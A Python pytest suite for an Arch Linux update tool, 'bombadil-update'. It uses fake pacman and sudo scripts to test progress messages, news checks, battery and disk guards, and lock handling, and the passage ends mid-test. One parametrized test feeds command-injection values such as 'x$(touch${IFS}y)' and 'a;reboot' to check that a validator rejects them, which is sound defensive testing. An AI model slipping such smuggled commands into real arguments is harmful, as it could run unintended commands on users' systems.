"""Updates: the program (bombadil-update), the quiet look (bombadil-updates-check), and the turn in agentd.

pacman, checkupdates, arch-audit and sudo are stand-ins on PATH that play a small system from files in a folder.
Their output is what pacman 7.1 prints with --noprogressbar into a pipe."""

import asyncio
import json
import os
import sys
import time
from datetime import datetime
from pathlib import Path
from types import SimpleNamespace

import pytest
from test_agentd import RecordingSnaps, _ask, _events_until, _start

from bombadil import agentd, launcher, narrate, procs, providers, snapshots, updates
from bombadil.updates import card, news, pacman, run, turn, waiting

ROOT = Path(__file__).resolve().parents[1]
UPDATE = ROOT / "bin" / "bombadil-update"

# pacman, playing the system in $WORLD.
FAKE_PACMAN = r'''#!/usr/bin/env python3
import os, sys, time
from pathlib import Path
W = Path(os.environ["WORLD"])
def lines(name):
    p = W / name
    return p.read_text().splitlines() if p.exists() else []
def note(text):
    with open(W / "ran", "a") as f: f.write(text + "\n")
def say(text):
    print(text, flush=True)
a = sys.argv[1:]
rows = [l.split() for l in lines("updates")]
if a[:1] == ["-Ql"]:
    for line in lines("files"):
        if line.split(" ")[0] in a[1:]: print(line)
elif a == ["-Qq"]: print("\n".join([r[0] for r in rows] + lines("installed")))
elif a == ["-Qm"]:
    out = lines("foreign")
    print("\n".join(out)) if out else sys.exit(1)
elif a[:1] == ["-Qqo"]: sys.exit(int((W / "kernel_owned").read_text()) if (W / "kernel_owned").exists() else 0)
elif a[:1] == ["-Slq"]: print("\n".join([r[0] for r in rows] + lines("repo")))
elif a[:1] == ["-Sup"]:
    cached = "--cachedir" not in a and (W / "cached").exists()
    for r in rows: print(f"{r[0]}|{0 if cached else 1000000}")
elif a[:1] == ["-Sp"]:
    for r in rows:
        if r[0] in a: print(f"file://{W}/cache/{r[0]}-{r[3]}-x86_64.pkg.tar.zst")
elif a[0] == "-Sw":
    note("fetch " + " ".join(x for x in a if x.endswith("-keyring")))
    say(":: Retrieving packages...")
    for r in rows:
        if r[0] in a: say(f" {r[0]}-{r[3]}-x86_64 downloading...")
elif a[0] == "-U":
    note("install " + " ".join(a))
    for name in [x for x in a[1:] if x.startswith("/")]:
        say("upgrading " + name.rsplit("/", 1)[1].rsplit("-", 3)[0] + "...")
    if (W / "slow_keys").exists():
        (W / "installing").write_text("x")
        while not (W / "go").exists(): time.sleep(0.05)
    (W / "updates").write_text("".join(f"{' '.join(r)}\n" for r in rows if not r[0].endswith("-keyring")))
    sys.exit(0)
elif a[0] == "-Suw":
    note("download " + " ".join(a))
    say(":: Starting full system upgrade...")
    say("resolving dependencies...")
    say(f"Packages ({len(rows)}) " + " ".join(f"{r[0]}-{r[3]}" for r in rows))
    say(":: Proceed with download? [Y/n] ")
    say(":: Retrieving packages...")
    for r in rows: say(f" {r[0]}-{r[3]}-x86_64 downloading...")
    if (W / "slow_download").exists():
        time.sleep(30)
    if (W / "download_fails").exists():
        say("error: failed retrieving file 'x' from mirror : The requested URL returned error: 404")
        say("error: failed to commit transaction (failed to retrieve some files)")
        sys.exit(1)
    say("checking keyring...")
    say("checking package integrity...")
elif a[0] == "-Syu":
    note("install " + " ".join(a))
    say(":: Synchronizing package databases...")
    say(" core downloading...")
    say(":: Starting full system upgrade...")
    say(f"Packages ({len(rows)}) " + " ".join(f"{r[0]}-{r[3]}" for r in rows))
    say("checking package integrity...")
    say(":: Running pre-transaction hooks...")
    say(":: Processing package changes...")
    for i, r in enumerate(rows):
        say(f"upgrading {r[0]}...")
        if r[0] == "bash": say("warning: /etc/bash.bashrc installed as /etc/bash.bashrc.pacnew")
        if i == 0 and (W / "slow_install").exists():
            (W / "installing").write_text("x")
            while not (W / "go").exists(): time.sleep(0.05)
    say(":: Running post-transaction hooks...")
    if (W / "dkms").exists():
        say("(1/2) Install DKMS modules...")
        for line in lines("dkms"): say(line)
    if (W / "hook_fails").exists():
        say("(1/1) Updating linux initcpios...")
        say("==> ERROR: module not found: 'acme'")
        say("error: command failed to execute correctly")
    say("( 1/1) Arming ConditionNeedsUpdate...")
    if (W / "install_fails").exists():
        print("error: failed to commit transaction (conflicting files)", file=sys.stderr, flush=True)
        sys.exit(1)
    (W / "updates").write_text("")
else:
    sys.exit(1)
'''

FAKES = {
    "pacman": FAKE_PACMAN,
    "checkupdates": '#!/bin/sh\n[ -e "$WORLD/offline" ] && { echo "==> ERROR: Cannot fetch updates" >&2; exit 1; }\n'
                    '[ -s "$WORLD/updates" ] || exit 2\ncat "$WORLD/updates"\n',
    "arch-audit": '#!/bin/sh\ncat "$WORLD/audit.json" 2>/dev/null || echo "[]"\n',
    "sudo": '#!/bin/sh\n[ "$1" = -n ] && shift\nexec "$@"\n',
    "vercmp": '#!/bin/sh\n[ "$1" = "$2" ] && echo 0 && exit\n[ "$(printf "%s\\n%s\\n" "$1" "$2" | sort -V | tail -1)" = "$1" ] '
              '&& echo 1 || echo -1\n',
    "systemctl": '#!/bin/sh\necho inactive\nexit 3\n',
    "busctl": '#!/bin/sh\necho "u ${METERED:-4}"\n',
    "systemd-inhibit": '#!/bin/sh\nexit 1\n',
}

FEED = """<?xml version="1.0"?><rss version="2.0"><channel>{items}</channel></rss>"""


def item(title: str, date: str = "Fri, 20 Nov 2026 10:00:00 +0000", guid: str | None = None) -> str:
    return (f"<item><title>{title}</title><guid>{guid or title.replace(' ', '-')}</guid><pubDate>{date}</pubDate>"
            f"<description>&lt;p&gt;Run &lt;code&gt;pacman -Rdd x&lt;/code&gt; first.&lt;/p&gt;</description></item>")


class World:
    def __init__(self, root: Path):
        self.root = root

    def write(self, name: str, text: str = ""):
        (self.root / name).write_text(text)

    def updates(self, *rows: str):
        self.write("updates", "".join(f"{r}\n" for r in rows))

    def news(self, *items: str):
        self.write("news.xml", FEED.format(items="".join(items)))

    def ran(self) -> list[str]:
        p = self.root / "ran"
        return p.read_text().splitlines() if p.exists() else []


@pytest.fixture
def world(tmp_path, monkeypatch):
    root = tmp_path / "world"
    fakes = tmp_path / "fakes"
    root.mkdir()
    fakes.mkdir()
    for name, body in FAKES.items():
        f = fakes / name
        f.write_text(body)
        f.chmod(0o755)
    desktop = root / "usr/share/applications/chromium.desktop"
    desktop.parent.mkdir(parents=True)
    desktop.write_text("[Desktop Entry]\nType=Application\nName=Chromium\nName[fr]=Navigateur\n")
    w = World(root)
    w.write("files", f"chromium {desktop}\n")
    w.write("pacman.log", "[2026-11-01T10:00:00+0000] [PACMAN] Running 'pacman -Syu'\n"
                          "[2026-11-01T10:00:00+0000] [PACMAN] starting full system upgrade\n"
                          "[2026-11-01T10:05:00+0000] [ALPM] transaction completed\n")
    w.news()
    w.updates("chromium 130.0-1 -> 131.0-1", "openssl 3.4.0-1 -> 3.4.1-1", "bash 5.2-1 -> 5.3-1")
    env = {
        "WORLD": str(root), "PATH": f"{fakes}:/usr/bin:/bin", "BOMBADIL_UPDATE_NO_UNIT": "1",
        "BOMBADIL_LIVE_MARKER": str(root / "live"), "BOMBADIL_PACMAN_LOCK": str(root / "db.lck"),
        "BOMBADIL_UPDATE_LOG_DIR": str(root), "BOMBADIL_STATE": str(tmp_path / "state"),
        "BOMBADIL_PACMAN_LOG": str(root / "pacman.log"), "BOMBADIL_NEWS_FEED": (root / "news.xml").as_uri(),
        "BOMBADIL_FREE_BYTES": str(10**11), "BOMBADIL_MODULES": str(root / "modules"),
        "BOMBADIL_PROC": str(root / "proc"), "BOMBADIL_UPDATES": str(root / "updates.json"),
        "BOMBADIL_AUR_RPC": "file:///nowhere", "XDG_CACHE_HOME": str(tmp_path / "cache"),
        "BOMBADIL_SYS": str(root / "sys"),
        "BOMBADIL_UPDATED": str(root / "updated.json"), "CHECKUPDATES_DB": str(root / "checkup-db"),
    }
    (root / "proc").mkdir()
    for key, value in env.items():
        monkeypatch.setenv(key, value)
    return w


def update(*args: str, records: bool = False):
    import subprocess
    env = {**os.environ, **({"BOMBADIL_UPDATE_RECORDS": "1"} if records else {})}
    return subprocess.run([sys.executable, str(UPDATE), *args], env=env, capture_output=True, text=True, timeout=60, check=False)


def records_of(out: str) -> list[dict]:
    return [json.loads(line[len(updates.RECORD):]) for line in out.split("\n") if line.startswith(updates.RECORD)]


def echoed(msgs: list[dict]) -> str:
    """What the stand-in provider was told: it says back each line of its prompt."""
    return "\n".join(m["text"].removeprefix("echo: ") for m in msgs if m.get("kind") == "text")


def plain(out: str) -> list[str]:
    return [line for line in out.split("\n") if line and not line.startswith(updates.RECORD)]


# -- pacman's lines --------------------------------------------------------------------------------------------------

REAL = """\
:: Synchronizing package databases...
 core downloading...
 extra downloading...
:: Starting full system upgrade...
resolving dependencies...
looking for conflicting packages...

Packages (3) linux-7.3.10.arch1-1  openssl-3.6.0-1  chromium-131.0-1

Total Download Size:  604.15 MiB

:: Proceed with installation? [Y/n]
:: Retrieving packages...
 linux-7.3.10.arch1-1-x86_64 downloading...
 chromium-131.0-1-x86_64 downloading...
 openssl-3.6.0-1-x86_64 downloading...
checking keyring...
checking package integrity...
loading package files...
checking for file conflicts...
:: Running pre-transaction hooks...
(1/1) Removing linux initcpios...
:: Processing package changes...
upgrading linux...
warning: /etc/bash.bashrc installed as /etc/bash.bashrc.pacnew
upgrading openssl...
upgrading chromium...
:: Running post-transaction hooks...
(1/2) Arming ConditionNeedsUpdate...
(2/2) Updating linux initcpios...
"""


def test_the_line_counts_through_pacmans_own_output():
    p = pacman.Progress({"chromium": "Chromium"})
    said = [w for line in REAL.splitlines() if (w := p.feed(line))]
    assert said == [
        "Downloading the kernel, 1 of 3", "Downloading Chromium, 2 of 3", "Downloading openssl, 3 of 3",
        "Checking what arrived", "Getting ready", "Updating the kernel, 1 of 3", "Updating openssl, 2 of 3",
        "Updating Chromium, 3 of 3", "Finishing up", "Finishing up, 1 of 2", "Finishing up, 2 of 2"]
    assert p.pacnew == ["/etc/bash.bashrc.pacnew"] and p.total == 3 and p.done == 3


def test_the_count_is_read_from_the_table_that_verbose_package_lists_print():
    p = pacman.Progress()
    p.feed("Package (72)                  Old Version               New Version               Net Change")
    assert p.feed("upgrading tzdata...") == "Updating tzdata, 1 of 72"


def test_the_database_downloads_are_not_counted_as_packages():
    p = pacman.Progress()
    assert [p.feed(x) for x in (":: Synchronizing package databases...", " core downloading...")] == [None, None]


@pytest.mark.parametrize("line, installing", [
    (":: Retrieving packages...", False), ("checking keyring...", False), (":: Running pre-transaction hooks...", True),
    ("upgrading x...", True), (":: Running post-transaction hooks...", True)])
def test_the_install_begins_with_the_hooks_before_it(line, installing):
    p = pacman.Progress()
    p.feed(line)
    assert p.installing() is installing


@pytest.mark.parametrize("error, words", [
    ("error: failed to commit transaction (conflicting files)", "Two packages want the same file"),
    ("error: database 'core' is not valid (invalid or corrupted database (PGP signature))",
     "A package's signature did not check out"),
    ("error: unable to lock database", "Something else is installing"),
    ("error: failed to synchronize all databases (unexpected error)", "The package servers did not answer"),
    ("error: Partition / too full", "The disk is full"),
    ("error: something new", "something new")])
def test_an_error_is_said_in_plain_words(error, words):
    assert pacman.failure_words(error) == words


def test_a_package_name_is_what_is_left_of_a_file_name():
    assert pacman.package_of("linux-7.3.10.arch1-1-x86_64") == "linux"
    assert pacman.package_of("python-http-client-1.2-3-any") == "python-http-client"


# -- Arch's news -------------------------------------------------------------------------------------------------------

def test_a_note_is_relevant_when_it_asks_a_step_and_is_not_about_a_package_you_do_not_have():
    items = news.parse(FEED.format(items="".join([
        item("mkinitcpio 42 requires manual intervention"), item("zabbix requires manual intervention"),
        item("Manual intervention needed for all users"), item("Our new logo"),
        item("Update to bash 5.3 to prevent remote code execution"), item("bash to be replaced by bash-ng"),
        item("bash requires manual intervention", date="Mon, 01 Jan 2024 10:00:00 +0000")])))
    since = news.last_full_update("[2026-11-01T10:00:00+0000] [PACMAN] starting full system upgrade\n"
                                  "[2026-11-01T10:05:00+0000] [ALPM] transaction completed\n")
    found = news.relevant(items, since, {"mkinitcpio", "bash"}, {"mkinitcpio", "bash", "zabbix"})
    assert sorted(i.title for i in found) == ["Manual intervention needed for all users",
                                              "mkinitcpio 42 requires manual intervention"]
    assert news.relevant(items, since, {"mkinitcpio"}, set(), {items[0].id}) != items
    assert "<" not in items[0].text and "pacman -Rdd x" in items[0].text


def test_a_feed_that_is_not_one_is_nothing():
    assert news.parse("<html>offline</html>") == [] and news.parse("not xml") == []


def test_the_last_full_update_is_the_last_one_that_completed():
    log = ("[2026-01-01T00:00:00+0000] [PACMAN] Running 'pacstrap'\n"
           "[2026-02-01T00:00:00+0000] [PACMAN] starting full system upgrade\n"
           "[2026-02-01T00:01:00+0000] [ALPM] transaction completed\n"
           "[2026-03-01T00:00:00+0000] [PACMAN] starting full system upgrade\n")
    assert news.last_full_update(log) == news.last_full_update(log.split("[2026-03")[0])
    assert news.last_full_update("[2026-01-01T00:00:00+0000] [PACMAN] Running 'x'\n") == 1767225600


# -- the card ----------------------------------------------------------------------------------------------------------

@pytest.mark.parametrize("count, security, words", [
    (214, 4, "214 updates, 4 of them security fixes"), (214, 1, "214 updates, 1 of them a security fix"),
    (1, 1, "1 update, a security fix"), (3, 0, "3 updates"), (0, 0, "")])
def test_the_card_says_what_is_waiting(count, security, words):
    assert card.summary({"count": count, "security": security}) == words


def test_the_card_is_a_list_card_the_bar_accepts():
    from bombadil import cards
    waiting = {"count": 214, "security": 4, "checked": time.time() - 7200, "downloaded": True,
               "news": [{"title": "x requires manual intervention"}], "aur": [["spotify-launcher", "1", "2"]]}
    shown, errors = cards.accept(card.build(waiting, time.time()))
    assert not errors and shown["via"] == "This computer"
    first = shown["rows"][0]
    assert first["title"] == "214 updates, 4 of them security fixes" and "Downloaded and ready" in first["sub"]
    assert [a["id"] for a in first["actions"]] == ["update"] and len(shown["rows"]) == 3
    assert card.build(waiting, time.time(), running=True)["rows"][0]["actions"] == []
    assert card.build({"count": 0, "checked": time.time()}, time.time())["rows"][0]["title"] == "Everything is up to date"
    assert card.build({}, time.time())["rows"][0]["title"] == "Not looked yet"


# -- words ---------------------------------------------------------------------------------------------------------------

@pytest.mark.parametrize("typed, kind", [
    ("update", "update"), ("Update now", "update"), ("updates", "updates"), ("any updates?", "updates"),
    ("update?", None), ("update the system", None), ("update firefox", None), ("!update", None)])
def test_the_words_that_mean_the_update_without_a_model(typed, kind):
    action = launcher.match(typed, [])
    assert (action.kind if action else None) == kind


def test_an_app_of_yours_called_updates_wins():
    from bombadil import apps
    mine = apps.App("updates", Path("/x"), "Updates")
    assert launcher.match("updates", [mine]).kind == "app"


@pytest.mark.parametrize("prompt, is_update", [
    ("!bombadil-update", True), ("!bombadil-update --news-done 0123456789abcdef,fedcba9876543210", True),
    ("!bombadil-update --news-done all", True), ("!bombadil-update | tee x", False),
    ("!bombadil-update --news-done tag:archlinux.org,2026-12-24:/news/x/", False),
    ("!bombadil-update --news-done x$(touch${IFS}y)", False),
    ("!bombadil-update --news-done a;reboot", False), ("!bombadil-update aur-diff x", False), ("update", False),
    ("!bombadil-updates-check", False)])
def test_only_the_update_itself_is_treated_as_one(prompt, is_update):
    assert updates.is_update_prompt(prompt) is is_update


def test_the_narrator_has_words_for_the_update_and_for_firmware():
    assert narrate.shell_step("bombadil-update").done == "Updated the system"
    assert narrate.shell_step("bombadil-update aur-diff foo").done is None
    assert narrate.shell_step("sudo fwupdmgr update").risk == narrate.IRREVERSIBLE
    assert narrate.shell_step("fwupdmgr get-updates").risk is None


# -- the program -------------------------------------------------------------------------------------------------------

def test_an_update_downloads_first_and_ends_with_one_line(world):
    r = update()
    assert r.returncode == 0, r.stdout + r.stderr
    out = plain(r.stdout)
    assert out[0] == "Looking for updates"
    assert "Downloading Chromium, 1 of 3" in out and "Updating Chromium, 1 of 3" in out
    assert "Updated 3 things, including Chromium." in out
    ran = world.ran()
    assert ran[0].startswith("download -Suw --dbpath") and "--logfile /dev/null" in ran[0]
    assert ran[1] == "install -Syu --noconfirm --noprogressbar"


def test_the_records_tell_agentd_where_it_is(world):
    world.write("audit.json", json.dumps([{"packages": ["openssl"], "status": "Fixed"}]))
    r = update(records=True)
    recs = records_of(r.stdout)
    phases = [x["phase"] for x in recs if "phase" in x]
    assert phases == ["download", "install", "done"] and {"changed": True} in recs
    receipt = next(x["receipt"] for x in recs if "receipt" in x)
    assert receipt["things"] == 3 and receipt["pacnew"] == ["/etc/bash.bashrc.pacnew"] and receipt["restart"] == []
    assert plain(r.stdout)[-1] == "Updated 3 things: Chromium and 1 security fix."
    assert any("Security fixes" == x.get("detail") for x in recs)


def test_a_new_kernel_asks_for_a_restart(world):
    world.updates("linux 7.1.1-1 -> 7.1.2-1")
    r = update(records=True)
    assert plain(r.stdout)[-1] == "Updated the kernel. Restart to finish: new kernel."
    assert next(x["receipt"] for x in records_of(r.stdout) if "receipt" in x)["restart"] == ["new kernel"]


def test_an_app_that_still_runs_its_old_files_is_named(world):
    binary = world.root / "usr/lib/chromium/chromium"
    with (world.root / "files").open("a") as f:
        f.write(f"chromium {binary}\n")
    proc = world.root / "proc/4242"
    proc.mkdir()
    (proc / "maps").write_text(f"55d0-55d1 r-xp 0 08:01 5 {binary} (deleted)\n")
    r = update()
    assert plain(r.stdout)[-1] == "Updated 3 things, including Chromium. Reopen Chromium to use the new version."


def test_nothing_waiting_is_said_and_nothing_runs(world):
    world.updates()
    r = update(records=True)
    assert plain(r.stdout) == ["Looking for updates", "Everything is up to date."]
    assert {"nothing": True} in records_of(r.stdout) and world.ran() == []


def test_offline_says_so_and_changes_nothing(world):
    world.write("offline")
    r = update()
    assert r.returncode == 1
    assert plain(r.stdout)[-1] == "I could not reach the package servers, so nothing was changed."
    assert world.ran() == []


def test_a_failed_download_changes_nothing(world):
    world.write("download_fails")
    r = update()
    assert r.returncode == 1
    assert plain(r.stdout)[-1] == "The update could not download: the package servers did not answer. Nothing was changed."
    assert all(not x.startswith("install") for x in world.ran())


def test_a_failed_install_says_how_far_it_got(world):
    world.write("install_fails")
    r = update()
    assert r.returncode == 1
    assert plain(r.stdout)[-1] == ("The update failed after 3 of 3: two packages want the same file. Undo goes back to "
                                   "before it.")


def test_arch_keys_come_first(world):
    """The keys are installed from the fetched file: no `pacman -Sy` leaves the lists ahead of the system."""
    world.updates("archlinux-keyring 1-1 -> 2-1", "bash 5.2-1 -> 5.3-1")
    r = update()
    assert r.returncode == 0
    ran = [x.split(" --noconfirm")[0] for x in world.ran()]
    assert ran[:2] == ["fetch archlinux-keyring", f"install -U --needed {world.root}/cache/archlinux-keyring-2-1-x86_64.pkg.tar.zst"]
    assert ran[-1] == "install -Syu"
    assert plain(r.stdout)[-1].startswith("Updated 2 things")


def test_the_keys_alone_are_an_update_not_nothing(world):
    world.updates("archlinux-keyring 1-1 -> 2-1")
    r = update(records=True)
    assert r.returncode == 0 and plain(r.stdout)[-1] == "Updated Arch's keys."
    assert not any(x.get("nothing") for x in records_of(r.stdout))


def test_a_download_that_fails_after_the_keys_says_the_keys_changed(world):
    world.updates("archlinux-keyring 1-1 -> 2-1", "bash 5.2-1 -> 5.3-1")
    world.write("download_fails")
    r = update()
    assert r.returncode == 1 and plain(r.stdout)[-1].endswith("Arch's keys were updated; nothing else was.")


def test_the_room_needed_counts_what_is_fetched_already(world, monkeypatch):
    world.write("cached")      # the quiet look has the packages: pacman would call each 0 bytes
    monkeypatch.setenv("BOMBADIL_FREE_BYTES", str((1 << 30) + 1000))
    assert update().returncode == 1 and world.ran() == []


def test_a_failed_setup_step_is_named_and_the_restart_is_not_urged(world):
    world.write("hook_fails")
    r = update(records=True)
    assert r.returncode == 0
    said = plain(r.stdout)[-1]
    assert "1 setup step failed (Updating linux initcpios): see Details before you restart." in said
    assert "Restart to finish" not in said
    details = [x["detail"] for x in records_of(r.stdout) if "detail" in x]
    assert any("module not found" in line for line in details)
    receipt = next(x["receipt"] for x in records_of(r.stdout) if "receipt" in x)
    assert receipt["broken"] == ["Updating linux initcpios"]


# What Arch's dkms hook (3.5.1) prints for a driver it cannot build. The hook itself ends well, so pacman says nothing.
NOT_BUILT = "==> WARNING: `dkms install --no-depmod broadcom-wl/6.30.223.271 -k 7.0.1-arch1-1' exited 10"
NO_HEADERS = "==> ERROR: Missing 7.0.1-arch1-1 kernel headers for module broadcom-wl/6.30.223.271."


@pytest.mark.parametrize("line", [NOT_BUILT, NO_HEADERS])
def test_a_driver_that_does_not_build_for_the_new_kernel_is_a_failed_setup_step(world, line):
    world.write("dkms", line + "\n")
    r = update(records=True)
    assert r.returncode == 0
    said = plain(r.stdout)[-1]
    assert "1 setup step failed (Install DKMS modules): see Details before you restart." in said
    assert "Restart to finish" not in said
    receipt = next(x["receipt"] for x in records_of(r.stdout) if "receipt" in x)
    assert receipt["broken"] == ["Install DKMS modules"]
    details = [x["detail"] for x in records_of(r.stdout) if "detail" in x]
    assert [d for d in details if "broadcom-wl/6.30.223.271" in d] == [f"  {line}"]


def test_a_driver_that_does_not_build_for_the_kernel_that_goes_is_no_failure(world):
    # kernel-modules-hook has put the old kernel's folder back, and dkms tries it too when the driver itself is updated.
    image = world.root / "modules/7.0.1-arch1-1/vmlinuz"
    image.parent.mkdir(parents=True)
    image.write_text("x")
    world.write("kernel_owned", "1")
    world.write("dkms", NOT_BUILT + "\n")
    r = update(records=True)
    assert "setup step" not in plain(r.stdout)[-1]
    assert next(x["receipt"] for x in records_of(r.stdout) if "receipt" in x)["broken"] == []


def supply(world, name: str, **values):
    at = world.root / "sys/class/power_supply" / name
    at.mkdir(parents=True, exist_ok=True)
    for key, value in values.items():
        (at / key).write_text(f"{value}\n")


def test_nothing_is_installed_on_a_battery_that_may_not_last(world):
    supply(world, "BAT0", type="Battery", status="Discharging", capacity=6)
    supply(world, "AC", type="Mains", online=0)
    r = update()
    assert r.returncode == 1 and plain(r.stdout)[-1] == "The battery is at 6%. Plug this computer in, then update."
    assert world.ran() == []                       # nothing fetched, and no step of Arch's asked for either
    supply(world, "AC", online=1)
    assert update().returncode == 0 and world.ran()[-1].startswith("install -Syu")


@pytest.mark.parametrize("supplies", [
    {"BAT0": {"type": "Battery", "status": "Discharging", "capacity": 20}},                         # enough
    {"BAT0": {"type": "Battery", "status": "Discharging"}},                                         # it does not say
    {"mouse": {"type": "Battery", "scope": "Device", "status": "Discharging", "capacity": 3}},      # not the computer's
])
def test_an_update_goes_on_when_the_battery_is_no_reason_to_wait(world, supplies):
    for name, values in supplies.items():
        supply(world, name, **values)
    assert update().returncode == 0 and world.ran()[-1].startswith("install -Syu")


def test_a_battery_that_ran_down_during_the_download_stops_it_before_the_install(world):
    supply(world, "BAT0", type="Battery", status="Discharging", capacity=40)
    fakes = Path(os.environ["PATH"].split(":")[0])
    pacman_ = fakes / "pacman"
    pacman_.write_text(pacman_.read_text().replace(
        'note("download " + " ".join(a))',
        'note("download " + " ".join(a)); (W / "sys/class/power_supply/BAT0/capacity").write_text("9\\n")'))
    r = update()
    assert r.returncode == 1 and plain(r.stdout)[-1].startswith("The battery is at 9%.")
    assert [line.split()[0] for line in world.ran()] == ["download"]


def test_an_app_from_flatpak_that_did_not_update_is_not_counted(world, monkeypatch, tmp_path):
    fakes = Path(os.environ["PATH"].split(":")[0])
    (fakes / "flatpak").write_text('#!/bin/sh\n[ "$1" = remote-ls ] && echo Acme && exit 0\necho "no space" >&2; exit 1\n')
    (fakes / "flatpak").chmod(0o755)
    world.updates()
    r = update()
    assert r.returncode == 1 and plain(r.stdout)[-1] == "1 app from Flatpak did not update: see Details."


def test_a_full_disk_stops_it_before_anything_is_downloaded(world, monkeypatch):
    monkeypatch.setenv("BOMBADIL_FREE_BYTES", "1000")
    r = update()
    assert r.returncode == 1 and plain(r.stdout)[-1].startswith("The disk is too full to update: it needs about 1.1 GB")
    assert world.ran() == []


def test_an_undo_waiting_for_its_restart_holds_the_update(world, tmp_path):
    state = tmp_path / "state"
    state.mkdir()
    boot = Path("/proc/sys/kernel/random/boot_id").read_text().strip()
    (state / "undo.json").write_text(json.dumps({"boot": boot, "snapshot": 3}))
    r = update()
    assert plain(r.stdout) == ["An undo is waiting for a restart. Restart first, then update."] and world.ran() == []


def test_the_live_stick_is_not_updated(world):
    world.write("live")
    assert plain(update().stdout) == ["This is the live system. Install Bombadil to disk to get updates."]


def test_a_lock_that_nothing_holds_is_removed(world):
    world.write("db.lck")
    assert update().returncode == 0 and not (world.root / "db.lck").exists()


def test_a_lock_that_a_pacman_holds_stops_the_update(world):
    world.write("db.lck")
    d = world.root / "proc/1234"
    d.mkdir()
    (d / "stat").write_text("1234 (pacman) S 1 1234 " + "0 " * 16 + "7 0\n")
    (d / "cmdline").write_bytes(b"pacman\0-Syu\0")
    (d / "status").write_text("Uid:\t0\t0\t0\t0\n")
    r = update()
    assert r.returncode == 1 and "Something else is installing" in r.stdout
    assert (world.root / "db.lck").exists() and world.ran() == []


def test_news_that_asks_a_step_stops_it_before_anything_is_fetched(world):
    world.news(item("bash requires manual intervention", guid="https://example.com/news/bash"))
    r = update(records=True)
    assert r.returncode == 3 and world.ran() == []
    found = next(x for x in records_of(r.stdout) if "news" in x)
    key = updates.news_key("https://example.com/news/bash")
    assert found["args"] == f"!bombadil-update --news-done {key}"
    assert plain(r.stdout)[-1] == "Arch says a step may be needed first: bash requires manual intervention"
    again = update("--news-done", key, records=True)
    assert again.returncode == 0 and len(world.ran()) == 2
    assert update(records=True).returncode == 0       # remembered: not asked twice


def test_a_step_that_is_done_is_remembered_when_the_battery_stops_the_update(world):
    world.news(item("bash requires manual intervention", guid="https://example.com/news/bash"))
    assert update().returncode == 3
    supply(world, "BAT0", type="Battery", status="Discharging", capacity=19)      # it ran down while the step was done
    r = update("--news-done", updates.news_key("https://example.com/news/bash"))
    assert r.returncode == 1 and plain(r.stdout)[-1].startswith("The battery is at 19%.") and world.ran() == []
    supply(world, "BAT0", status="Charging")
    assert update().returncode == 0                   # not asked for a second time


def test_news_done_all_skips_the_check(world):
    world.news(item("bash requires manual intervention"))
    assert update("--news-done", "all").returncode == 0


def test_the_quiet_look_counts_what_waits_and_installs_nothing(world):
    world.write("audit.json", json.dumps([{"packages": ["openssl"]}]))
    world.news(item("bash requires manual intervention"))
    from bombadil.updates import check
    assert check.main([]) == 0
    found = json.loads((world.root / "updates.json").read_text())
    assert (found["count"], found["security"], found["downloaded"]) == (3, 1, True)
    assert found["news"] == [{"id": "bash-requires-manual-intervention", "title": "bash requires manual intervention"}]
    assert json.loads((world.root / "updated.json").read_text() if (world.root / "updated.json").exists()
                      else "{}").get("news_done") is None
    assert [p[0] for p in found["packages"]] == ["chromium", "openssl", "bash"] and world.ran() == []
    from bombadil import greet_sources
    assert greet_sources.updates()[0].value == "3/1"    # the welcome line counts from the same file


def test_a_metered_link_is_looked_at_but_not_downloaded_over(world, monkeypatch):
    monkeypatch.setenv("METERED", "1")
    from bombadil.updates import check
    check.main([])
    assert json.loads((world.root / "updates.json").read_text())["downloaded"] is False


def test_a_look_that_cannot_reach_the_servers_keeps_the_last_answer(world):
    (world.root / "updates.json").write_text('{"count": 2}')
    world.write("offline")
    from bombadil.updates import check
    assert check.main([]) == 0 and json.loads((world.root / "updates.json").read_text()) == {"count": 2}


def test_only_a_pacman_on_the_systems_own_lists_counts_as_installing(monkeypatch):
    def pacman(cmdline):
        return {1: procs.Proc(1, 0, 0, 1, "pacman", cmdline)}
    monkeypatch.setattr(procs, "all_procs", lambda root=None: pacman("pacman\0-Sw\0--dbpath\0/x/checkup-db"))
    assert not run.pacman_running()          # the quiet look's download
    monkeypatch.setattr(procs, "all_procs", lambda root=None: pacman("pacman\0-Syu"))
    assert run.pacman_running()


def test_the_systems_own_mark_comes_before_pacmans_log(world):
    """An undo takes the mark back with the update; pacman.log still tells of the upgrade that is gone."""
    assert news.since_of({"updated": 5.0}) == 5.0
    assert news.since_of({}) == news.last_full_update()


def test_a_failed_upgrade_followed_by_an_install_is_not_a_full_update():
    log = ("[2026-01-01T10:00:00+0000] [PACMAN] Running 'pacman -Syu'\n"
           "[2026-01-01T10:00:00+0000] [PACMAN] starting full system upgrade\n"
           "[2026-01-01T10:05:00+0000] [ALPM] transaction completed\n"
           "[2026-03-01T10:00:00+0000] [PACMAN] Running 'pacman -Syu'\n"
           "[2026-03-01T10:00:00+0000] [PACMAN] starting full system upgrade\n"
           "[2026-04-01T10:00:00+0000] [PACMAN] Running 'pacman -S htop'\n"
           "[2026-04-01T10:00:05+0000] [ALPM] transaction completed\n")
    assert news.last_full_update(log) == datetime.fromisoformat("2026-01-01T10:00:00+00:00").timestamp()


def test_check_for_updates_does_not_answer_from_an_old_look():
    old = {"count": 0, "checked": 1000}
    assert card.stale(old, 1000 + 3 * 86400) and not card.stale(old, 1000 + 60)
    assert card.answer(old, 1000 + 3 * 86400) == "Everything is up to date, as of 3 days ago. I could not look just now."
    assert card.answer(old, 1000 + 60) == "Everything is up to date."
    assert card.answer({}, 0) == "I could not look for updates just now."


@pytest.mark.parametrize("said, waits", [("Do this.\nUPDATE: WAIT", True), ("**UPDATE: WAIT.**", True),
                                         ('"UPDATE: WAIT"', True), ("No need to UPDATE: WAIT here.", False)])
def test_the_word_that_holds_the_update_is_read_however_it_is_dressed(said, waits):
    assert turn.wants_to_wait(said) is waits


def test_the_closing_line():
    assert run.closing_line(["linux", "chromium", "x"], {"chromium": "Chromium"}, 2, 0, ["new kernel"], []) == (
        "Updated 3 things: Chromium and 2 security fixes. Restart to finish: new kernel.")
    assert run.closing_line(["openssl"], {}, 1, 0, [], []) == "Updated openssl, a security fix."
    assert run.closing_line([f"p{i}" for i in range(214)] + ["hyprland", "chromium"], {"chromium": "Chromium"}, 4, 0,
                            [], []) == "Updated 216 things: Chromium, Hyprland and 4 security fixes."


def test_the_aur_recipe_is_read_and_exactly_that_commit_is_built(tmp_path, monkeypatch, world):
    import subprocess
    repo = tmp_path / "origin/foo.git"
    repo.mkdir(parents=True)
